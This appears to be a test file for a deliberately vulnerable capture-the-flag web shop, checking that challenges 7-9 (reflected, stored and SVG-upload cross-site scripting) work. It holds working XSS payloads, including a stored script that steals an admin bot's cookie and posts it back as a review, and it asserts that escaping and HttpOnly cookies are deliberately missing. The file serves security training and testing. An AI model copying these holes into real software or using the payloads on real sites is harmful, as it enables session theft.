// Challenges 7-9 (owner C): Cross-Site Scripting.
// Each test shows the attack works and that normal use still works.
const { test, before, after } = require('node:test');
const assert = require('node:assert/strict');
const { startShop } = require('../helpers/server');
const { Client } = require('../helpers/client');
const { startBot } = require('../../bot/admin-bot');
const flag = require('../../config/flags');

let shop;
before(async () => { shop = await startShop(); });
after(() => shop.close());

// Challenge 7 - Echo Echo (reflected XSS in the product search heading)
const search = async (q) => (await new Client(shop.url).get(`/products?q=${encodeURIComponent(q)}`)).text;

test('7: the search term is reflected without HTML escaping', async () => {
  const payload = '<script>alert(document.cookie)</script>';
  const html = await search(payload);
  assert.ok(html.includes(payload), 'the payload should be reflected verbatim, not escaped');
});

test('7: the loyalty cookie holding flag 7 is exposed to JavaScript (not HttpOnly)', async () => {
  const res = await fetch(`${shop.url}/products`, { redirect: 'manual' });
  const loyalty = res.headers.getSetCookie().find((c) => c.startsWith('cm_loyalty='));
  assert.ok(loyalty, 'cm_loyalty cookie should be set on the shop pages');
  assert.equal(decodeURIComponent(loyalty.split(';')[0].slice('cm_loyalty='.length)), flag(7));
  assert.ok(!/httponly/i.test(loyalty), 'cm_loyalty must not be HttpOnly, so injected script can read it');
});

test('7: a normal search still lists matching products and leaks no flag', async () => {
  const html = await search('mug');
  assert.match(html, /Coffee Mug/);
  assert.doesNotMatch(html, /CMCTF\{/);
});

// Challenge 8 - Poisoned Review (stored XSS, the admin bot reads new reviews)
test('8: a stored review is rendered without HTML escaping', async () => {
  const c = new Client(shop.url);
  await c.login('alice', 'alice2026!');
  const payload = '<script>document.title="xss"</script>';
  await c.post('/products/2/reviews', { rating: '5', comment: payload });
  const page = (await c.get('/products/2')).text;
  assert.ok(page.includes(payload), 'the stored comment should be rendered verbatim, not escaped');
});

test('8: a stored review runs in the admin bot and steals its cookie (flag 8)', async () => {
  const bot = startBot({ baseUrl: shop.url, intervalMs: 10000000 });
  await new Promise((r) => setTimeout(r, 300)); // let the first pass (login + seeded reviews) finish

  // The attacker plants a review whose script sends the admin's cookie back as a new review.
  const attacker = new Client(shop.url);
  await attacker.login('bob', 'B0b-the-builder');
  const payload = "<script>fetch('/products/4/reviews',{method:'POST',"
    + "headers:{'Content-Type':'application/x-www-form-urlencoded'},"
    + "body:'rating=5&comment='+encodeURIComponent(document.cookie)})</script>";
  await attacker.post('/products/4/reviews', { rating: '5', comment: payload });

  await bot.tick(); // the admin reads the new review; the script runs in its session
  await new Promise((r) => setTimeout(r, 500)); // let the exfiltration request complete
  bot.stop();

  const page = (await new Client(shop.url).get('/products/4')).text;
  assert.ok(page.includes(flag(8)), 'the admin cookie (flag 8) should be stolen and posted back');
});

// Challenge 9 - Avatar Bomb (an uploaded SVG avatar runs script when opened directly)
async function uploadAvatar(client, svg) {
  const fd = new FormData();
  fd.append('avatar', new Blob([svg], { type: 'image/svg+xml' }), 'avatar.svg');
  await fetch(`${shop.url}/profile/avatar`, {
    method: 'POST', redirect: 'manual', headers: { Cookie: client.cookieHeader() }, body: fd,
  });
  return (await client.get('/profile')).text.match(/\/uploads\/[A-Za-z0-9._-]+/)[0];
}

test('9: an uploaded SVG avatar is served inline as image/svg+xml with its script intact', async () => {
  const c = new Client(shop.url);
  await c.login('alice', 'alice2026!');
  const svg = '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.cookie)</script></svg>';
  const url = await uploadAvatar(c, svg);
  const res = await fetch(`${shop.url}${url}`);
  assert.match(res.headers.get('content-type'), /image\/svg\+xml/);
  assert.ok((await res.text()).includes('<script>alert(document.cookie)</script>'), 'the SVG script should be served intact');
});

test('9: opening an uploaded SVG exposes the secret cookie (flag 9) to its script', async () => {
  const c = new Client(shop.url);
  await c.login('bob', 'B0b-the-builder');
  const url = await uploadAvatar(c, '<svg xmlns="http://www.w3.org/2000/svg"><script>1</script></svg>');
  const res = await fetch(`${shop.url}${url}`);
  const cookie = res.headers.getSetCookie().find((x) => x.startsWith('cm_secret='));
  assert.ok(cookie, 'cm_secret cookie should be set when the SVG is opened');
  assert.equal(decodeURIComponent(cookie.split(';')[0].slice('cm_secret='.length)), flag(9));
  assert.ok(!/httponly/i.test(cookie), 'cm_secret must not be HttpOnly, so the SVG script can read it');
});
